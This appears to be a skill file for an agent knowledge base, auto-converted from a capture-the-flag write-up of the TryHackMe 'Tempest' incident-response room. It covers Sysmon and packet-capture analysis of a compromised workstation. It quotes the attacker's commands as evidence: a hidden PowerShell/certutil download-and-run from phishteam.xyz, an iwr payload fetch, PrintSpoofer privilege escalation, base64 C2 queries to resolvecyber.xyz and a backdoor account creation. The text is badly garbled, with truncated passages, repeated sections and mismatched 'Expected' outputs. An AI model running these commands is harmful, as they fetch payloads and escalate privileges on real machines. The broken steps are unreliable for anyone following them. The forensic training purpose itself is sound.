---
id: challenge-tempest-fbd1a7
name: Tempest
description: You are tasked to conduct an investigation from a workstation affected by a full attack chain.
category: forensics
triggers: [tempest, network_forensics, unknown]
tools: [file, wireshark, responder]
artifacts: [.pcapng]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-83af3b639e02
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Tempest

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-83af3b639e02.json` (`TECH-7886A0E4F17982C1`)
**Source validation:** `imported`

## When to use

- Tempest
- network_forensics
- Unknown

## Steps

### 1. Introduction

Start Machine This room aims to introduce the process of analysing endpoint and network logs from a compromised asset. Given the artefacts, we will aim to uncover the incident from the Tempest machine. In this scenario, you will be tasked to be one of the Incident Responders that will focus on handling and analysing the captured artefacts of a compromised machine. ﻿Prerequisites ﻿Before we start, this room requires basic knowledge of endpoint and network security analysis. It is highly recommend

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ xfreerdp /v:{target_ip} /u:user /p:Investigatem3! /cert:ignore +clipboard /dynamic-resolution /drive:share,/tmp /size:85%

### 2. Preparation - Tools and Artifacts

In this task, we will prepare the artefacts and introduce the tools needed for the investigation. Compare by hash Before conducting the investigation, one of the most important steps is to compare the artefacts by their hashes. It is a common practice to verify if the artefacts are expected as it is. You can get the hashes of each artefact by running Powershell from the taskbar and executing the following commands: powershell.exe powershell.exe powershell.exe Toolset The toolset needed for this Documented artifact: PS C:\Users\user> cd '.\Desktop\Incident Files\'

**Expected:** PS C:\Users\user\Desktop\Incident Files> Get-FileHash -Algorithm SHA256 * Algorithm Hash Path --------- ---- ---- SHA256 CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6 C:\Users\user\Desktop\Incident Files\capture.pcapng SHA256 665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F C:\Users\user\Desktop\Incident Files\sysmon.evtx SHA256 D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60 C:\Users\user\Desktop\Incident Files\windows.evtx using tools from Er

### 3. Preparation - Tools and Artifacts (command 2)

In this task, we will prepare the artefacts and introduce the tools needed for the investigation. Compare by hash Before conducting the investigation, one of the most important steps is to compare the artefacts by their hashes. It is a common practice to verify if the artefacts are expected as it is. You can get the hashes of each artefact by running Powershell from the taskbar and executing the following commands: powershell.exe powershell.exe powershell.exe Toolset The toolset needed for this Documented artifact: PS C:\Users\user\Desktop\Incident Files> ls Directory: C:\Users\user\Desktop\Incident Files Mode LastWriteTime Length Name –––– ––––––––––––– –––––– –––– –a–––– 6/21/2022 1:46 AM 17479060 capture.pcapng –a–––– 6/21/2022 1:30 AM 3215360 sysmon.evtx –a–––– 6/21/2022 1:29 AM 1118208 windows.evtx

**Expected:** PS C:\Users\user\Desktop\Incident Files> Get-FileHash -Algorithm SHA256 * Algorithm Hash Path --------- ---- ---- SHA256 CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6 C:\Users\user\Desktop\Incident Files\capture.pcapng SHA256 665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F C:\Users\user\Desktop\Incident Files\sysmon.evtx SHA256 D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60 C:\Users\user\Desktop\Incident Files\windows.evtx using tools from Er

### 4. Preparation - Tools and Artifacts (command 3)

In this task, we will prepare the artefacts and introduce the tools needed for the investigation. Compare by hash Before conducting the investigation, one of the most important steps is to compare the artefacts by their hashes. It is a common practice to verify if the artefacts are expected as it is. You can get the hashes of each artefact by running Powershell from the taskbar and executing the following commands: powershell.exe powershell.exe powershell.exe Toolset The toolset needed for this Documented artifact: PS C:\Users\user\Desktop\Incident Files> Get-FileHash -Algorithm SHA256 .\capture.pcapng Algorithm Hash Path ––––––––– –––– –––– SHA256 CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6 C:\Users\user\...

**Expected:** PS C:\Users\user\Desktop\Incident Files> Get-FileHash -Algorithm SHA256 * Algorithm Hash Path --------- ---- ---- SHA256 CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6 C:\Users\user\Desktop\Incident Files\capture.pcapng SHA256 665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F C:\Users\user\Desktop\Incident Files\sysmon.evtx SHA256 D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60 C:\Users\user\Desktop\Incident Files\windows.evtx using tools from Er

### 5. Initial Access - Malicious Document

Tempest Incident In this incident, you will act as an Incident Responder from an alert triaged by one of your Security Operations Center analysts. The analyst has confirmed that the alert has a CRITICAL severity that needs further investigation. As reported by the SOC analyst, the intrusion started from a malicious document. In addition, the analyst compiled the essential information generated by the alert as listed below: The malicious document has a .doc extension. The user downloaded the mali

**Expected:** Using TimeLine Explorer search WinWord.exe {"EventData":{"Data":[{"@Name":"RuleName","#text":"Downloads"},{"@Name":"UtcTime","#text":"2022-06-20 17:13:14.228"},{"@Name":"ProcessGuid","#text":"4bbef3ae-aaa8-62b0-2e0a-000000000700"},{"@Name":"ProcessId","#text":"496"},{"@Name":"Image","#text":"C:\\Program Files (x86)\\Microsoft Office\\Root\\Office16\\WINWORD.EXE"},{"@Name":"TargetFilename","#text":"C:\\Users\\benimaru\\Downloads\\~$ee_magicules.doc"},{"@Name":"CreationUtcTime","#text":"2022-06-20

### 6. Initial Access - Stage 2 execution

Malicious Document - Stage 2 Based on the initial findings, we discovered that there is a stage 2 execution: The document has successfully executed an encoded base64 command. Decoding this string reveals the exact command chain executed by the malicious document. Investigation Guide With the following discoveries, we may refer again to the cheatsheet to continue with the investigation: The Autostart execution reflects explorer.exe as its parent process ID. Child processes of explorer.exe within Documented artifact: appdata environment variable The default value of the environment variable APPDATA is **C:\Users\username\AppData\Roaming**. C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup search explorer.exe "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -noni certutil -urlcache -split -f 'http://phishteam.xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe filter by event id 1 then search fi

**Expected:** reveals the exact command chain executed by the malicious document.

### 7. Initial Access - Malicious Document Traffic

Malicious Document Traffic Based on the collected findings, we discovered that the attacker fetched the stage 2 payload remotely: We discovered the Domain and IP invoked by the malicious document on Sysmon logs. There is another domain and IP used by the stage 2 payload logged from the same data source. Investigation Guide Since we have discovered network-related artefacts, we may again refer to our cheatsheet, which focuses on Network Log Analysis: We can now use Brim and Wireshark to investiga

```bash
/9ab62b5?q=cHdkIC0gDQpQYXRoICAgICAgICAgICAgICAgDQotLS0tICAgICAgICAgICAgICAgDQpDOlxXaW5kb3dzXHN5c3RlbTMyDQoNCg0K

from base64

pwd -
Path
----
C:\Windows\system32

_path=="http" "phishteam.xyz" | sort ts

host
phishteam.xyz
uri
/02dcf07/index.html

http://phishteam.xyz/02dcf07/index.html

_path=="http" "resolvecyber.xyz"

?q=

method
GET
host
resolvecyber.xyz
uri
/9ab62b5?q=bmV0IGxvY2FsZ3JvdXAgYWRtaW5pc3RyYX

Nim httpclient/1.6.6
```

### 8. Discovery - Internal Reconnaissance

Internal Reconnaissance Based on the collected findings, we have discovered that the malicious binary continuously uses the C2 traffic: We can easily decode the encoded string in the network traffic. The traffic contains the command and output executed by the attacker. Investigation Guide To continue with the investigation, we may focus on the following information: Find network and process events connecting to the malicious domain. Find network events that contain an encoded command. We can use Documented artifact: _path=="http" "" id.resp_p== | cut ts, host, id.resp_p, uri | sort ts d2hvYW1pIC0gdGVtcGVzdFxiZW5pbWFydQ0K whoami - tempest\benimaru cHdkIC0gDQpQYXRoICAgICAgICAgICAgICAgDQotLS0tICAgICAgICAgICAgICAgDQpDOlxXaW5kb3dzXHN5c3RlbTMyDQoNCg0K pwd - Path ---- C:\Windows\system32 ZGlyIEM6XFVzZXJzIC0gDQoNCiAgICBEaXJlY3Rvcnk6IEM6XFVzZXJzDQoNCg0KTW9kZSAgICAgICAgICAgICAgICBMYXN0V3JpdGVUaW1lICAgICAgICAgTGVuZ3RoIE5hbWUgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg

**Expected:** output executed by the attacker.

### 9. Privilege Escalation - Exploiting Privileges

Privilege Escalation Based on the collected findings, the attacker gained a stable shell through a reverse socks proxy. Investigation Guide With this, we can focus on the following network and endpoint events: Look for events executed after the successful execution of the reverse socks proxy tool. Look for potential privilege escalation attempts, as the attacker has already established a persistent low-privilege access. Significant Data Sources: Packet Capture Sysmon Answer the questions below A

```bash
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" iwr http://phishteam.xyz/02dcf07/spf.exe -outfile spf.exe

search spf.exe

MD5=108DA75DE148145B8F056EC0827F1665,SHA256=8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D,IMPHASH=545A81240793F9CA97306FA5B3AD76DF

https://www.virustotal.com/gui/file/8524fbc0d73e711e69d60c64f1f1b7bef35c986705880643dd4d5e17779e586d

looks like the same steps I'd done it :)

from clement
https://github.com/itm4n/PrintSpoofer

"C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe
```

### 10. Actions on Objective - Fully-owned Machine

Fully-Owned Machine Now, the attacker has gained administrative privileges inside the machine. Find all persistence techniques used by the attacker. In addition, the unusual executions are related to the malicious C2 binary used during privilege escalation. Investigation Guide Now, we can rely on our cheatsheet to investigate events after a successful privilege escalation: Useful Brim filter to get all HTTP requests related to the malicious C2 traffic : _path=="http" "" id.resp_p== | cut ts, hos Documented artifact: _path=="http" "resolvecyber.xyz" id.resp_p==8080 | cut ts, host, id.resp_p, uri | sort ts d2hvYW1pIC0gbnQgYXV0aG9yaXR5XHN5c3RlbQ0K whoami - nt authority\system cHdkIC0gDQpQYXRoICAgICAgICAgICAgICAgDQotLS0tICAgICAgICAgICAgICAgDQpDOlxXaW5kb3dzXHN5c3RlbTMyDQoNCg0K pwd - Path ---- C:\Windows\system32 bmV0IHVzZXIgc2h1bmEgcHJpbmNlc3MgLSA= net user shuna princess - bmV0IHVzZXJzIC0gDQpVc2VyIGFjY291bnRzIGZvciBcXA0KDQotLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS

## Placeholders to review

`GET`, `SHA256`, `IMPHASH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
